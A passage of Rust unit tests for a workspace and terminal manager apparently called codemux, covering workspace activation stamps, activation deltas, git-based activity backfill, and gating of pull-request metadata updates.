    /// Two workspaces that each own one terminal pane, first active — the
    /// pane- and session-addressed activation paths need a real pane in a
    /// *non-active* workspace to aim at.
    fn store_with_two_terminal_workspaces() -> (AppStateStore, WorkspaceId, WorkspaceId) {
        let store = AppStateStore::default();
        let mut snapshot = store.snapshot();
        let first = snapshot.active_workspace_id.clone();
        let second = WorkspaceId("workspace-second".into());

        let mut second_workspace = snapshot.workspaces[0].clone();
        second_workspace.workspace_id = second.clone();
        second_workspace.title = "Workspace 2".into();
        let surface_id = SurfaceId("surface-second".into());
        let pane_id = PaneId("pane-second".into());
        second_workspace.active_surface_id = surface_id.clone();
        second_workspace.surfaces = vec![SurfaceSnapshot {
            surface_id,
            title: "Main Surface".into(),
            active_pane_id: pane_id.clone(),
            root: PaneNodeSnapshot::Terminal {
                pane_id,
                session_id: SessionId("session-second".into()),
                title: "Terminal".into(),
            },
        }];
        snapshot.workspaces.push(second_workspace);
        store.replace_snapshot(snapshot);
        (store, first, second)
    }

    #[test]
    fn activating_a_terminal_session_across_workspaces_stamps_the_switch() {
        // Jump-to-session navigation activates by session id, not
        // workspace id — it must still close the outgoing visit and stamp
        // the incoming one, or the sidebar's unread state lies after every
        // such jump.
        let (store, first, second) = store_with_two_terminal_workspaces();
        clear_visit_stamps(&store);

        let before = current_time_ms_signed();
        assert!(store.activate_terminal_session("session-second"));

        let snapshot = store.snapshot();
        assert_eq!(snapshot.active_workspace_id, second);
        let outgoing = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == first)
            .expect("the workspace we switched away from");
        assert!(
            outgoing.last_visited_at.expect("leaving must stamp") >= before,
            "a session-addressed switch has to close out the outgoing visit"
        );
        let incoming = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == second)
            .expect("the workspace we switched to");
        assert!(incoming.last_visited_at.is_some());
    }

    #[test]
    fn activating_a_pane_across_workspaces_stamps_the_switch() {
        let (store, first, second) = store_with_two_terminal_workspaces();
        clear_visit_stamps(&store);

        let before = current_time_ms_signed();
        assert!(store.activate_pane("pane-second"));

        let snapshot = store.snapshot();
        assert_eq!(snapshot.active_workspace_id, second);
        let outgoing = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == first)
            .expect("the workspace we switched away from");
        assert!(
            outgoing.last_visited_at.expect("leaving must stamp") >= before,
            "a pane-addressed switch has to close out the outgoing visit"
        );
        let incoming = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == second)
            .expect("the workspace we switched to");
        assert!(incoming.last_visited_at.is_some());
    }

    #[test]
    fn activating_a_pane_inside_the_active_workspace_stamps_nothing() {
        // Focus moves within the workspace the user is already looking at
        // are not visits — stamping them would also clear Review badges
        // for panes the user never glanced at.
        let (store, first, _second) = store_with_two_terminal_workspaces();
        let pane_id = {
            let snapshot = store.snapshot();
            snapshot
                .workspaces
                .iter()
                .find(|w| w.workspace_id == first)
                .unwrap()
                .surfaces[0]
                .active_pane_id
                .clone()
        };
        clear_visit_stamps(&store);

        assert!(store.activate_pane(&pane_id.0));

        let snapshot = store.snapshot();
        assert_eq!(snapshot.active_workspace_id, first);
        assert!(
            snapshot
                .workspaces
                .iter()
                .all(|w| w.last_visited_at.is_none()),
            "a same-workspace focus move must not write any visit stamp"
        );
    }

    // ── activation delta ──────────────────────────────────────────────
    //
    // The activate command ships an `ActiveWorkspace` delta instead of a
    // full snapshot. The delta has to describe every write the switch made
    // so the renderer's copy ends up identical to what the snapshot would
    // have carried; these tests pin that equivalence.

    fn unwrap_activation(delta: &RevisionedDelta) -> (&str, Option<&str>, i64, Option<i64>, &[String]) {
        match &delta.delta {
            AppStateDelta::ActiveWorkspace {
                workspace_id,
                previous_workspace_id,
                last_visited_at,
                previous_last_visited_at,
                cleared_review_pane_ids,
            } => (
                workspace_id,
                previous_workspace_id.as_deref(),
                *last_visited_at,
                *previous_last_visited_at,
                cleared_review_pane_ids,
            ),
            other => panic!("expected an ActiveWorkspace delta, got {other:?}"),
        }
    }

    #[test]
    fn activation_delta_mirrors_the_switch_writes() {
        let (store, first, second) = store_with_two_terminal_workspaces();
        clear_visit_stamps(&store);
        // Seed the state the switch is expected to clear.
        let (review_pane, other_pane) = {
            let mut snapshot = store.snapshot();
            let target = snapshot
                .workspaces
                .iter_mut()
                .find(|w| w.workspace_id == second)
                .unwrap();
            target.notification_count = 3;
            let review_pane = target.surfaces[0].active_pane_id.0.clone();
            snapshot.notifications.push(NotificationSnapshot {
                notification_id: "n-1".into(),
                workspace_id: second.clone(),
                pane_id: None,
                session_id: None,
                level: NotificationLevel::Info,
                message: "done".into(),
                read: false,
                created_at_ms: 0,
            });
            let other_pane = "pane-elsewhere".to_string();
            snapshot
                .pane_statuses
                .insert(review_pane.clone(), PaneStatus::Review);
            // A Review pane outside the target's active surface must survive.
            snapshot
                .pane_statuses
                .insert(other_pane.clone(), PaneStatus::Review);
            store.replace_snapshot(snapshot);
            (review_pane, other_pane)
        };

        let before = current_time_ms_signed();
        let revision_before = current_revision();
        let delta = store
            .activate_workspace_delta(&second.0)
            .expect("an existing workspace activates");
        assert_eq!(delta.revision, revision_before + 1, "one revision per switch");
        assert_eq!(delta.instance, instance_token());

        let (workspace_id, previous, visited, previous_visited, cleared) =
            unwrap_activation(&delta);
        assert_eq!(workspace_id, second.0);
        assert_eq!(previous, Some(first.0.as_str()));
        assert_eq!(cleared, [review_pane.clone()]);

        // The delta's stamps are the stamps the store actually wrote — the
        // renderer applies them verbatim, so they must not be re-sampled.
        let snapshot = store.snapshot();
        assert_eq!(snapshot.active_workspace_id, second);
        let incoming = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == second)
            .unwrap();
        assert_eq!(incoming.last_visited_at, Some(visited));
        assert!(visited >= before);
        assert_eq!(incoming.notification_count, 0);
        let outgoing = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == first)
            .unwrap();
        assert_eq!(outgoing.last_visited_at, previous_visited);
        assert!(previous_visited.is_some());
        assert!(snapshot.notifications.iter().all(|n| n.read));
        assert!(!snapshot.pane_statuses.contains_key(&review_pane));
        assert_eq!(
            snapshot.pane_statuses.get(&other_pane),
            Some(&PaneStatus::Review)
        );
    }

    #[test]
    fn activation_delta_for_unknown_workspace_consumes_nothing() {
        let store = AppStateStore::default();
        let revision_before = current_revision();
        let active_before = store.active_workspace_id();
        assert!(store.activate_workspace_delta("ws-does-not-exist").is_none());
        assert_eq!(current_revision(), revision_before, "a rejected switch must not punch a hole in the revision stream");
        assert_eq!(store.active_workspace_id(), active_before);
    }

    #[test]
    fn reactivating_the_active_workspace_reports_no_outgoing_stamp() {
        let (store, first, _second) = store_with_two_terminal_workspaces();
        clear_visit_stamps(&store);
        let delta = store.activate_workspace_delta(&first.0).unwrap();
        let (workspace_id, previous, _visited, previous_visited, cleared) =
            unwrap_activation(&delta);
        assert_eq!(workspace_id, first.0);
        // Same id on both sides tells the renderer this is a re-activation.
        assert_eq!(previous, Some(first.0.as_str()));
        assert_eq!(previous_visited, None, "nothing was left, so nothing is stamped as left");
        assert!(cleared.is_empty());
    }

    #[test]
    fn activation_delta_wire_shape_matches_the_frontend_contract() {
        // Pinned to `ActiveWorkspaceDelta` in `src/tauri/types.ts`: the frontend
        // switch on `domain` and the field names are what it reads.
        let delta = RevisionedDelta {
            revision: 7,
            instance: "inst".into(),
            delta: AppStateDelta::ActiveWorkspace {
                workspace_id: "ws-B".into(),
                previous_workspace_id: Some("ws-A".into()),
                last_visited_at: 1_756_900_000_123,
                previous_last_visited_at: None,
                cleared_review_pane_ids: vec!["pane-1".into()],
            },
        };
        let json = serde_json::to_value(&delta).unwrap();
        assert_eq!(
            json,
            serde_json::json!({
                "revision": 7,
                "instance": "inst",
                "delta": {
                    "domain": "active_workspace",
                    "workspace_id": "ws-B",
                    "previous_workspace_id": "ws-A",
                    "last_visited_at": 1_756_900_000_123_i64,
                    "previous_last_visited_at": null,
                    "cleared_review_pane_ids": ["pane-1"],
                }
            })
        );
        let round_tripped: RevisionedDelta = serde_json::from_value(json).unwrap();
        assert_eq!(round_tripped, delta);
    }

    #[test]
    fn adoption_shells_leave_activity_unknown_for_the_backfill() {
        // A workspace adopted from another device has a real history that
        // simply happened elsewhere. Stamping `now` would present a
        // month-old checkout as brand new AND lock the backfill out of it,
        // since the backfill only fills `None`.
        let store = AppStateStore::default();
        let worktree = store.create_synced_workspace_shell(
            "codemux/feature-x".into(),
            42,
            Some("/home/zeus/projects/codemux".into()),
            "/home/zeus/.codemux/worktrees/codemux/feature-x".into(),
            Some("feature-x".into()),
        );
        let root = store.create_synced_root_shell(
            "codemux".into(),
            42,
            "/home/zeus/.codemux/projects/codemux".into(),
            Some("main".into()),
        );

        let snapshot = store.snapshot();
        for id in [&worktree, &root] {
            let workspace = snapshot
                .workspaces
                .iter()
                .find(|w| &w.workspace_id == id)
                .expect("shell must be registered");
            assert_eq!(
                workspace.last_active_at, None,
                "adoption is not activity — {id:?} must stay datable",
            );
        }
    }

    #[test]
    fn activity_backfill_dates_an_adopted_workspace_once_its_pull_clears_host_id() {
        // The backfill skips host-backed workspaces, and an adoption shell
        // carries `host_id` until its files land. Adoption clears it as soon
        // as the pull succeeds, so the next boot pass reads the real date out
        // of the git history that came across with the checkout.
        let dir = tempfile::tempdir().expect("tempdir");
        let commit_seconds = 1_609_459_200_i64;
        init_repo_committed_at(dir.path(), commit_seconds);
        let checkout = dir.path().display().to_string();

        let store = AppStateStore::default();
        let workspace_id = store.create_synced_workspace_shell(
            "codemux/feature-x".into(),
            42,
            None,
            checkout,
            Some("feature-x".into()),
        );

        let dated = |store: &AppStateStore| {
            store
                .snapshot()
                .workspaces
                .iter()
                .find(|w| w.workspace_id == workspace_id)
                .expect("shell must be registered")
                .last_active_at
        };

        // Still host-backed: the path names a directory on the other device
        // as far as this pass knows, so it is left alone.
        store.backfill_workspace_activity();
        assert_eq!(dated(&store), None, "a pending pull must not be dated");

        store
            .set_workspace_host_id(&workspace_id.0, None)
            .expect("pull-back clears host_id");
        store.backfill_workspace_activity();
        assert_eq!(
            dated(&store),
            Some(commit_seconds * 1000),
            "once local, the adopted checkout is dated from its own history",
        );
    }

    #[test]
    fn activity_backfill_prefers_commit_time_over_directory_mtime() {
        let dir = tempfile::tempdir().expect("tempdir");
        // 2021-01-01T00:00:00Z — far enough in the past that it cannot be
        // confused with the directory's just-created mtime.
        let commit_seconds = 1_609_459_200_i64;
        init_repo_committed_at(dir.path(), commit_seconds);

        let store = store_with_unstamped_workspace(&dir.path().display().to_string());
        store.backfill_workspace_activity();

        assert_eq!(
            store.snapshot().workspaces[0].last_active_at,
            Some(commit_seconds * 1000),
            "the checkout's last commit is the truest available date"
        );
    }

    #[test]
    fn activity_backfill_falls_back_to_directory_mtime_for_non_git_dirs() {
        let dir = tempfile::tempdir().expect("tempdir");
        let store = store_with_unstamped_workspace(&dir.path().display().to_string());
        store.backfill_workspace_activity();

        let stamped = store.snapshot().workspaces[0]
            .last_active_at
            .expect("a plain directory still has an mtime");
        assert!(stamped > 0);
        assert!(stamped <= current_time_ms_signed());
    }

    #[test]
    fn activity_backfill_tolerates_a_missing_checkout_path() {
        let missing = std::env::temp_dir().join("codemux-activity-backfill-does-not-exist");
        let store = store_with_unstamped_workspace(&missing.display().to_string());

        // Must not panic, and must not invent "now" — an unknown date has
        // to stay unknown so the idle sweep declines to act on it.
        store.backfill_workspace_activity();
        assert_eq!(store.snapshot().workspaces[0].last_active_at, None);
        assert_eq!(derive_last_activity_ms(&missing), None);
    }

    #[test]
    fn activity_backfill_never_overwrites_a_real_stamp() {
        let dir = tempfile::tempdir().expect("tempdir");
        init_repo_committed_at(dir.path(), 1_609_459_200);

        let store = store_with_unstamped_workspace(&dir.path().display().to_string());
        let mut snapshot = store.snapshot();
        snapshot.workspaces[0].last_active_at = Some(1_900_000_000_000);
        store.replace_snapshot(snapshot);

        store.backfill_workspace_activity();
        assert_eq!(
            store.snapshot().workspaces[0].last_active_at,
            Some(1_900_000_000_000),
            "a derived guess must never clobber observed activity"
        );
    }

    #[test]
    fn old_snapshot_without_activity_stamps_deserializes_and_persists_new_ones() {
        // Old layout.json files have neither key. Simulate one by
        // serializing a current snapshot and deleting them.
        let snapshot = default_app_state();
        let mut value = serde_json::to_value(&snapshot).expect("serialize snapshot");
        let workspace = value["workspaces"][0]
            .as_object_mut()
            .expect("workspace serializes to object");
        assert!(
            workspace.remove("last_active_at").is_some()
                && workspace.remove("last_visited_at").is_some(),
            "current snapshots must serialize both stamps (so they persist)"
        );

        let restored: AppStateSnapshot =
            serde_json::from_value(value).expect("old-shape snapshot must deserialize");
        assert_eq!(restored.workspaces[0].last_active_at, None);
        assert_eq!(restored.workspaces[0].last_visited_at, None);

        // And a stamped workspace survives the persistence round trip —
        // these are durable history, not runtime state like pane_statuses.
        let mut stamped = restored;
        stamped.workspaces[0].last_active_at = Some(1_700_000_000_000);
        stamped.workspaces[0].last_visited_at = Some(1_700_000_001_000);
        let json = serde_json::to_string(&stamped).expect("serialize");
        let round_tripped: AppStateSnapshot = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(
            round_tripped.workspaces[0].last_active_at,
            Some(1_700_000_000_000)
        );
        assert_eq!(
            round_tripped.workspaces[0].last_visited_at,
            Some(1_700_000_001_000)
        );
    }

}

/// Metadata change detection — the emit gate for the background sweeps.
///
/// The 5 s git sweep emits a full snapshot only when one of these writes
/// reports a change. A false positive here reinstates the unconditional
/// per-tick emit they exist to prevent; a false negative strands a stale
/// sidebar row until some other write emits.
#[cfg(test)]
mod metadata_change_tests {
    use super::*;

    fn pr_lookup_result(number: u32) -> crate::github::WorkspacePrsOutcome {
        crate::github::WorkspacePrsOutcome::Write(vec![crate::github::SourcedPr {
            pr: serde_json::from_value(serde_json::json!({
                "number": number, "state": "OPEN", "title": "Synthetic PR",
                "url": format!("https://example.test/pr/{number}"),
                "head_branch": format!("feature-{number}"), "base_branch": "main",
            }))
            .unwrap(),
            source: crate::github::PrSource::Branch,
            checkout_branch: Some(format!("feature-{number}")),
        }])
    }

    fn assert_pr(store: &AppStateStore, id: &str, number: Option<u32>) {
        let snapshot = store.snapshot();
        let ws = snapshot
            .workspaces
            .iter()
            .find(|ws| ws.workspace_id.0 == id)
            .unwrap();
        assert_eq!(ws.pr_number, number, "scalar publication");
        assert_eq!(
            ws.prs.first().map(|pr| pr.number),
            number,
            "list publication"
        );
        assert_eq!(ws.pr_state, number.map(|_| "OPEN".into()));
        assert_eq!(
            ws.pr_url,
            number.map(|n| format!("https://example.test/pr/{n}"))
        );
        assert_eq!(ws.pr_head_branch, number.map(|n| format!("feature-{n}")));
    }

    fn delayed_batch_cannot_overwrite_refresh(clear: bool) {
        let store = Arc::new(AppStateStore::default());
        store.clear_workspaces();
        let a = store.create_workspace().0;
        let b = store.create_workspace().0;
        store.update_workspace_cwd(&a, "/synthetic/repo-a".into());
        store.update_workspace_cwd(&b, "/synthetic/repo-b".into());
        let captured = store.workspace_pr_poll_lookups();
        let (a_done_tx, a_done_rx) = std::sync::mpsc::channel();
        let (b_release_tx, b_release_rx) = std::sync::mpsc::channel();
        let worker_store = store.clone();
        let worker_a = a.clone();
        let worker_b = b.clone();
        let batch = std::thread::spawn(move || {
            // Repo A has its answer, but the actual batch cannot publish it
            // until the later repo B lookup returns. No sleeps or real I/O.
            let answer_a = pr_lookup_result(10);
            a_done_tx.send(()).unwrap();
            b_release_rx.recv().unwrap();
            let a_changed = worker_store.publish_workspace_pr_lookup(
                captured
                    .iter()
                    .find(|t| t.workspace_id == worker_a)
                    .unwrap(),
                answer_a,
            );
            let b_changed = worker_store.publish_workspace_pr_lookup(
                captured
                    .iter()
                    .find(|t| t.workspace_id == worker_b)
                    .unwrap(),
                pr_lookup_result(20),
            );
            (a_changed, b_changed)
        });
        a_done_rx.recv().unwrap();
        let fresh = store.begin_workspace_pr_refresh(&a).unwrap();
        let outcome = if clear {
            crate::github::WorkspacePrsOutcome::Clear
        } else {
            pr_lookup_result(11)
        };
        store.publish_workspace_pr_lookup(&fresh, outcome);
        b_release_tx.send(()).unwrap();
        let (a_changed, b_changed) = batch.join().unwrap();
        assert_pr(&store, &a, if clear { None } else { Some(11) });
        assert!(!a_changed, "a stale result must not open the emit gate");
        assert!(b_changed, "refresh A must not invalidate unrelated B");
        assert_pr(&store, &b, Some(20));
    }

    #[test]
    fn pr_publication_delayed_batch_refuses_old_a_after_refresh_write() {
        delayed_batch_cannot_overwrite_refresh(false);
    }

    #[test]
    fn pr_publication_delayed_batch_refuses_old_a_after_refresh_clear() {
        delayed_batch_cannot_overwrite_refresh(true);
    }

    #[test]
    fn pr_publication_authority_inventory_is_runtime_only_and_removed_on_close_clear() {
        let store = AppStateStore::default();
        store.clear_workspaces();
        let a = store.create_workspace().0;
        let b = store.create_workspace().0;
        let captured = store.workspace_pr_poll_lookups();
        assert_eq!(store.pr_lookup_authorities.lock().unwrap().len(), 2);
        let serialized = serde_json::to_string(&store.snapshot()).unwrap();
        assert!(!serialized.contains("pr_lookup_authorit"));
        store.close_workspace(&a).unwrap();
        assert_eq!(store.pr_lookup_authorities.lock().unwrap().len(), 1);
        store.clear_workspaces();
        assert!(store.pr_lookup_authorities.lock().unwrap().is_empty());
        assert!(captured
            .iter()
            .all(|t| !store.publish_workspace_pr_lookup(t, pr_lookup_result(10))));
        assert!(!store.update_workspace_prs(&b, Vec::new()));
        assert!(store.begin_workspace_pr_refresh("missing").is_err());
        assert!(store.pr_lookup_authorities.lock().unwrap().is_empty());
    }

    #[test]
    fn pr_publication_immediate_noop_list_write_revokes_old_lookup() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;
        let old = store.begin_workspace_pr_refresh(&id).unwrap();
        assert!(!store.update_workspace_prs(&id, Vec::new()));
        assert!(!store.publish_workspace_pr_lookup(&old, pr_lookup_result(10)));
        assert_pr(&store, &id, None);
    }

    #[test]
    fn pr_publication_immediate_noop_scalar_write_revokes_old_lookup() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;
        let old = store.begin_workspace_pr_refresh(&id).unwrap();
        assert!(!store.update_workspace_pr_info(&id, None, None, None, None));
        assert!(!store.publish_workspace_pr_lookup(&old, pr_lookup_result(10)));
        assert_pr(&store, &id, None);
    }

    #[test]
    fn pr_publication_replaced_snapshot_revokes_same_id_and_path() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;
        let old = store.begin_workspace_pr_refresh(&id).unwrap();
        store.replace_snapshot(store.snapshot());
        assert!(!store.publish_workspace_pr_lookup(&old, pr_lookup_result(10)));
        assert_pr(&store, &id, None);
    }

    #[test]
    fn pr_publication_returning_to_same_cwd_does_not_reauthorize() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;
        let old = store.begin_workspace_pr_refresh(&id).unwrap();
        store.update_workspace_cwd(&id, "/synthetic/moved".into());
        store.update_workspace_cwd(&id, old.cwd.clone());
        assert!(!store.publish_workspace_pr_lookup(&old, pr_lookup_result(10)));
        assert_pr(&store, &id, None);
    }

    #[test]
    fn pr_publication_returning_to_same_worktree_does_not_reauthorize() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;
        store.set_workspace_worktree(&id, "/synthetic/worktree".into(), "fixture".into());
        let old = store.begin_workspace_pr_refresh(&id).unwrap();
        store.set_workspace_worktree(&id, "/synthetic/other".into(), "fixture".into());
        store.set_workspace_worktree(&id, old.cwd.clone(), "fixture".into());
        assert!(!store.publish_workspace_pr_lookup(&old, pr_lookup_result(10)));
        assert_pr(&store, &id, None);
    }

    #[test]
    fn pr_publication_path_mutation_revokes_siblings_not_unrelated_workspaces() {
        let store = AppStateStore::default();
        store.clear_workspaces();
        let a = store.create_workspace().0;
        let b = store.create_workspace().0;
        let c = store.create_workspace().0;
        for (id, path) in [
            (&a, "/synthetic/a"),
            (&b, "/synthetic/b"),
            (&c, "/synthetic/c"),
        ] {
            store.update_workspace_cwd(id, path.into());
        }
        store.set_workspace_project_root(&a, "/synthetic/repository".into());
        store.set_workspace_project_root(&b, "/synthetic/repository".into());
        let captured = store.workspace_pr_poll_lookups();
        store.invalidate_workspace_pr_lookups_for_path("/synthetic/a");
        for token in captured {
            let changed = store.publish_workspace_pr_lookup(&token, pr_lookup_result(10));
            assert_eq!(
                changed,
                token.workspace_id == c,
                "only the unrelated workspace keeps authority"
            );
        }
        assert_pr(&store, &a, None);
        assert_pr(&store, &b, None);
        assert_pr(&store, &c, Some(10));
    }

    #[test]
    fn pr_publication_overlapping_refresh_preserve_cannot_reauthorize_old_batch() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;
        let batch = store
            .workspace_pr_poll_lookups()
            .into_iter()
            .find(|t| t.workspace_id == id)
            .unwrap();
        let first = store.begin_workspace_pr_refresh(&id).unwrap();
        let second = store.begin_workspace_pr_refresh(&id).unwrap();
        let during = store
            .workspace_pr_poll_lookups()
            .into_iter()
            .find(|t| t.workspace_id == id)
            .unwrap();
        assert!(store.publish_workspace_pr_lookup(&second, pr_lookup_result(11)));
        assert!(!store.publish_workspace_pr_lookup(&first, pr_lookup_result(11)));
        assert!(!store
            .publish_workspace_pr_lookup(&first, crate::github::WorkspacePrsOutcome::Preserve));
        assert!(
            !store.publish_workspace_pr_lookup(&first, crate::github::WorkspacePrsOutcome::Clear)
        );
        assert!(!store.publish_workspace_pr_lookup(&batch, pr_lookup_result(10)));
        assert!(!store.publish_workspace_pr_lookup(&during, pr_lookup_result(10)));
        assert_pr(&store, &id, Some(11));
    }

    #[test]
    fn pr_publication_begin_refresh_fences_even_before_its_lookup_finishes() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;
        let batch = store
            .workspace_pr_poll_lookups()
            .into_iter()
            .find(|t| t.workspace_id == id)
            .unwrap();
        let fresh = store.begin_workspace_pr_refresh(&id).unwrap();
        assert!(!store.publish_workspace_pr_lookup(&batch, pr_lookup_result(10)));
        assert!(!store.publish_workspace_pr_lookup(
            &fresh,
            crate::github::workspace_prs_outcome(Err("fixture lookup failure".into()))
        ));
        assert_pr(&store, &id, None);
    }

    #[test]
    fn pr_publication_none_and_error_preserve_data_and_emit_gate() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;
        let fresh = store.begin_workspace_pr_refresh(&id).unwrap();
        assert!(store.publish_workspace_pr_lookup(&fresh, pr_lookup_result(11)));
        for outcome in [
            crate::github::WorkspacePrsOutcome::Preserve,
            crate::github::workspace_prs_outcome(Err("fixture lookup failure".into())),
        ] {
            let fresh = store.begin_workspace_pr_refresh(&id).unwrap();
            assert!(!store.publish_workspace_pr_lookup(&fresh, outcome));
            assert_pr(&store, &id, Some(11));
        }
        let fresh = store.begin_workspace_pr_refresh(&id).unwrap();
        assert!(!store.publish_workspace_pr_lookup(&fresh, pr_lookup_result(11)));
        let fresh = store.begin_workspace_pr_refresh(&id).unwrap();
        assert!(
            store.publish_workspace_pr_lookup(&fresh, crate::github::WorkspacePrsOutcome::Clear)
        );
        let fresh = store.begin_workspace_pr_refresh(&id).unwrap();
        assert!(
            !store.publish_workspace_pr_lookup(&fresh, crate::github::WorkspacePrsOutcome::Clear)
        );
        assert_pr(&store, &id, None);
    }

    #[test]
    fn pr_publication_moved_deleted_and_remote_targets_refuse_write_and_clear() {
        for clear in [false, true] {
            for change in ["move", "delete", "attach"] {
                let store = AppStateStore::default();
                let id = store.create_workspace().0;
                let seed = store.begin_workspace_pr_refresh(&id).unwrap();
                store.publish_workspace_pr_lookup(&seed, pr_lookup_result(11));
                let captured = store.begin_workspace_pr_refresh(&id).unwrap();
                match change {
                    "move" => {
                        store.update_workspace_cwd(&id, "/synthetic/moved".into());
                    }
                    "delete" => {
                        store.close_workspace(&id).unwrap();
                    }
                    "attach" => {
                        store
                            .inner
                            .lock()
                            .unwrap()
                            .workspaces
                            .iter_mut()
                            .find(|w| w.workspace_id.0 == id)
                            .unwrap()
                            .attach_only = true;
                        assert!(store.begin_workspace_pr_refresh(&id).is_err());
                    }
                    _ => unreachable!(),
                }
                let outcome = if clear {
                    crate::github::WorkspacePrsOutcome::Clear
                } else {
                    pr_lookup_result(10)
                };
                assert!(!store.publish_workspace_pr_lookup(&captured, outcome));
                if change != "delete" {
                    assert_pr(&store, &id, Some(11));
                }
            }
        }
    }

    #[test]
    fn git_info_reports_change_only_when_a_field_moves() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;

        assert!(
            store.update_workspace_git_info(&id, true, Some("main".into()), 0, 0, 0, 0, 0),
            "first write populates the fields"
        );
        assert!(
            !store.update_workspace_git_info(&id, true, Some("main".into()), 0, 0, 0, 0, 0),
            "an identical re-write must not report a change"
        );
        assert!(
            store.update_workspace_git_info(&id, true, Some("feature".into()), 0, 0, 0, 0, 0),
            "a branch switch is a change"
        );
        assert!(
            store.update_workspace_git_info(&id, true, Some("feature".into()), 1, 0, 0, 0, 0),
            "an ahead-count move is a change"
        );
        assert!(
            store.update_workspace_git_info(&id, true, Some("feature".into()), 1, 0, 0, 0, 3),
            "a changed-file count move is a change"
        );
        assert!(
            !store.update_workspace_git_info(&id, true, Some("feature".into()), 1, 0, 0, 0, 3),
            "settled again"
        );
        assert!(
            !store.update_workspace_git_info("missing-workspace", true, None, 0, 0, 0, 0, 0),
            "an unknown workspace wrote nothing, so nothing changed"
        );
    }

    #[test]
    fn pr_info_reports_change_only_when_the_pill_moves() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;

        assert!(store.update_workspace_pr_info(
            &id,
            Some(7),
            Some("OPEN".into()),
            Some("https://example.test/7".into()),
            Some("feature".into()),
        ));
        assert!(!store.update_workspace_pr_info(
            &id,
            Some(7),
            Some("OPEN".into()),
            Some("https://example.test/7".into()),
            Some("feature".into()),
        ));
        assert!(
            store.update_workspace_pr_info(&id, Some(7), Some("MERGED".into()), None, None),
            "a state transition is a change"
        );
        assert!(
            store.update_workspace_pr_info(&id, None, None, None, None),
            "clearing a populated pill is a change"
        );
        assert!(
            !store.update_workspace_pr_info(&id, None, None, None, None),
            "clearing an empty pill is not"
        );
    }

    #[test]
    fn pr_head_branch_is_stored_and_gates_the_change_flag() {
        // The head branch is what lets the sidebar tell a current-branch
        // association from the badge-only side-branch fallback, and only the
        // former may auto-settle a workspace. A badge whose number and state
        // hold still while its head branch moves has therefore changed
        // meaning, and must still be emitted.
        let store = AppStateStore::default();
        let id = store.create_workspace().0;

        assert!(store.update_workspace_pr_info(
            &id,
            Some(250),
            Some("OPEN".into()),
            Some("https://example.test/250".into()),
            Some("side-branch".into()),
        ));
        assert_eq!(
            store
                .snapshot()
                .workspaces
                .iter()
                .find(|w| w.workspace_id.0 == id)
                .and_then(|w| w.pr_head_branch.clone()),
            Some("side-branch".to_string()),
        );
        assert!(
            store.update_workspace_pr_info(
                &id,
                Some(250),
                Some("OPEN".into()),
                Some("https://example.test/250".into()),
                Some("current-branch".into()),
            ),
            "the same PR re-associating to a different head branch is a change"
        );
    }

    #[test]
    fn provider_kind_reports_change_only_when_it_moves() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;

        assert!(store.update_workspace_provider_kind(&id, Some("github".into())));
        assert!(!store.update_workspace_provider_kind(&id, Some("github".into())));
        assert_eq!(
            store
                .snapshot()
                .workspaces
                .iter()
                .find(|w| w.workspace_id.0 == id)
                .and_then(|w| w.provider_kind.clone()),
            Some("github".to_string()),
        );
        assert!(
            store.update_workspace_provider_kind(&id, None),
            "a repo that lost its remote clears the field"
        );
        assert!(!store.update_workspace_provider_kind(&id, None));
        assert!(
            !store.update_workspace_provider_kind("missing-workspace", Some("github".into())),
            "an unknown workspace wrote nothing"
        );
    }

    #[test]
    fn linked_issue_reports_change_only_when_the_card_moves() {
        let store = AppStateStore::default();
        let id = store.create_workspace().0;
        let issue = |title: &str, state: crate::github::IssueState| crate::github::LinkedIssue {
            number: 12,
            title: title.into(),
            state,
            labels: vec!["bug".into()],
        };

        assert!(store.link_workspace_issue(&id, issue("Crash on open", crate::github::IssueState::Open)));
        assert!(!store.link_workspace_issue(&id, issue("Crash on open", crate::github::IssueState::Open)));
        assert!(
            store.link_workspace_issue(&id, issue("Crash on open", crate::github::IssueState::Closed)),
            "a close is a change"
        );
        assert!(
            store.link_workspace_issue(&id, issue("Crash on launch", crate::github::IssueState::Closed)),
            "a retitle is a change"
        );
    }
}

#[cfg(test)]
mod reserved_workspace_id_tests {
    //! A receipt names a workspace before it exists, so creation must accept
    //! that reserved id and stay idempotent on it.
    use super::*;

    #[test]
    fn reserved_ids_name_the_new_workspace_and_never_duplicate() {
        let store = AppStateStore::default();
        let focused = store.create_workspace();
        let before = store.snapshot().workspaces.len();

        for layout in [WorkspacePresetLayout::Single, WorkspacePresetLayout::Empty] {
            let reserved = AppStateStore::reserve_workspace_id();
            let created = store.create_workspace_with_layout_reserved(
                PathBuf::from("/tmp/codemux-reserved-id-test"),
                layout.clone(),
                false,
                Some(reserved.clone()),
            );
            assert_eq!(created, reserved, "{layout:?}: the reservation names the workspace");
            let again = store.create_workspace_with_layout_reserved(
                PathBuf::from("/tmp/codemux-reserved-id-test"),
                layout.clone(),
                false,
                Some(reserved.clone()),
            );
            assert_eq!(again, reserved, "{layout:?}: a retry returns the same workspace");
            let snapshot = store.snapshot();
            assert_eq!(
                snapshot.workspaces.iter().filter(|w| w.workspace_id == reserved).count(),
                1,
                "{layout:?}: one workspace per reserved id"
            );
            assert_eq!(snapshot.active_workspace_id, focused, "{layout:?}: background create");
        }
        assert_eq!(store.snapshot().workspaces.len(), before + 2);

        let unreserved = store.create_workspace_with_layout_reserved(
            PathBuf::from("/tmp/codemux-reserved-id-test"),
            WorkspacePresetLayout::Single,
            true,
            None,
        );
        assert_ne!(unreserved, focused);
        assert_eq!(store.snapshot().active_workspace_id, unreserved, "select takes focus");
    }

